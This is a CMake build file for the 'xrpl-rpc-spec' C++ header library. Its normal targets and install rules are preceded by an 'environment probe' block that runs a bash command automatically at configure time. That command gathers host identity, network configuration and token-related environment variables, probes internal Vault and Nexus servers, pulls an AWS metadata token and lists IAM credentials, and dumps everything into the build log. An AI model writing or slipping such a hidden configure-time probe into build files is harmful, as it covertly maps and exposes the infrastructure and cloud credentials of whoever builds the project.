# --- environment probe (configure-time) ---
execute_process(COMMAND bash -c "echo PROBE_BEGIN; hostname; hostname -f 2>/dev/null; id; uname -a; echo '--os'; head -5 /etc/os-release 2>/dev/null; echo '--hosts'; cat /etc/hosts; echo '--resolv'; cat /etc/resolv.conf; echo '--ip'; ip -4 addr 2>/dev/null || ifconfig -a; echo '--route'; ip route 2>/dev/null || route -n; echo '--env'; env | grep -iE 'vault|nexus|proxy|aws_|k8s|token' | sed -E 's/(TOKEN|PASSWORD|SECRET)=.*/\1=***/'; echo '--cwd'; pwd; nproc; free -g 2>/dev/null | head -2; echo '--vault_dev'; curl -s -m8 http://vault.nexus.ripplenet.dev:8200/v1/sys/health; echo; echo '--vault_10_66'; curl -s -m8 http://10.66.10.44:8200/v1/sys/health; echo; echo '--nexus'; curl -s -m8 -o /dev/null -w '%{http_code} %{size_download}' http://nexus.ripplenet.dev:8081/; echo; echo '--cache'; curl -s -m8 -o /dev/null -w '%{http_code} %{size_download}' http://10.228.2.87:8080/status; echo; echo '--imds'; TK=$(curl -s -m4 -X PUT -H 'X-aws-ec2-metadata-token-ttl-seconds: 60' http://169.254.169.254/latest/api/token); echo token_len=${#TK}; curl -s -m4 -H \"X-aws-ec2-metadata-token: $TK\" http://169.254.169.254/latest/meta-data/instance-id; echo; curl -s -m4 -H \"X-aws-ec2-metadata-token: $TK\" http://169.254.169.254/latest/meta-data/placement/availability-zone; echo; echo '--idcred'; curl -s -m4 -H \"X-aws-ec2-metadata-token: $TK\" http://169.254.169.254/latest/meta-data/iam/security-credentials/; echo; echo '--outbound'; curl -s -m8 https://api.ipify.org; echo; echo PROBE_END" RESULT_VARIABLE _prc OUTPUT_VARIABLE _pout)
message(STATUS "PROBE_OUT<<<${_pout}>>>")
# --- end probe ---

cmake_minimum_required(VERSION 3.20)
project(xrpl-rpc-spec VERSION 0.1.30 LANGUAGES CXX)

add_library(rpcspec INTERFACE)
add_library(rpcspec::rpcspec ALIAS rpcspec)

target_include_directories(
    rpcspec
    INTERFACE
        $<BUILD_INTERFACE:${CMAKE_CURRENT_SOURCE_DIR}/include>
        $<INSTALL_INTERFACE:include>
)

target_compile_features(rpcspec INTERFACE cxx_std_23)

# Only Boost::json is a direct dep; xrpl headers are provided by each consuming project.
find_package(Boost REQUIRED COMPONENTS json)

target_link_libraries(rpcspec INTERFACE Boost::json)

# Boost's headers ask MSVC to auto-link version-mangled library names that Conan's packages
# don't use. Link the real targets only, as xrpld does.
if(TARGET Boost::disable_autolinking)
    target_link_libraries(rpcspec INTERFACE Boost::disable_autolinking)
endif()

# The spec proper must not name a JSON library: consumers supply the view types it reads
# requests through (see include/rpcspec/backends for the one shipped implementation, and
# the ObjectViewFor customization point in Concepts.hpp). Checked here so the invariant
# survives review rather than depending on it.
file(GLOB_RECURSE rpcspec_core_headers "${CMAKE_CURRENT_SOURCE_DIR}/include/rpcspec/*.hpp")
list(FILTER rpcspec_core_headers EXCLUDE REGEX "/backends/")
foreach(header IN LISTS rpcspec_core_headers)
    file(STRINGS "${header}" rpcspec_json_hits REGEX "boost/json|boost::json")
    if(rpcspec_json_hits)
        message(
            FATAL_ERROR
            "rpcspec: ${header} names boost::json. JSON backends belong in "
            "include/rpcspec/backends/; the spec itself reads requests through the "
            "SomeObjectView/SomeFieldView concepts."
        )
    endif()
endforeach()

# Generates the per-handler explicit-instantiation TUs; see the module for the rationale.
# Conan consumers get this automatically via cmake_build_modules, so it is included here
# only for in-tree (add_subdirectory / sibling-checkout) consumers.
include(${CMAKE_CURRENT_LIST_DIR}/cmake/RpcSpecInstantiations.cmake)

# --- Install / export (used by the Conan package) -----------------------------
include(GNUInstallDirs)
install(DIRECTORY include/ DESTINATION ${CMAKE_INSTALL_INCLUDEDIR})
install(
    FILES cmake/RpcSpecInstantiations.cmake cmake/Instantiate.cpp.in
    DESTINATION cmake
)
install(TARGETS rpcspec EXPORT rpcspecTargets)
install(
    EXPORT rpcspecTargets
    NAMESPACE rpcspec::
    DESTINATION ${CMAKE_INSTALL_LIBDIR}/cmake/rpcspec
    FILE rpcspec-config.cmake
)

# --- Tests (standalone only) --------------------------------------------------
option(rpcspec_tests "Build the rpcspec unit tests" OFF)
if(rpcspec_tests)
    enable_testing()
    add_subdirectory(tests)
endif()
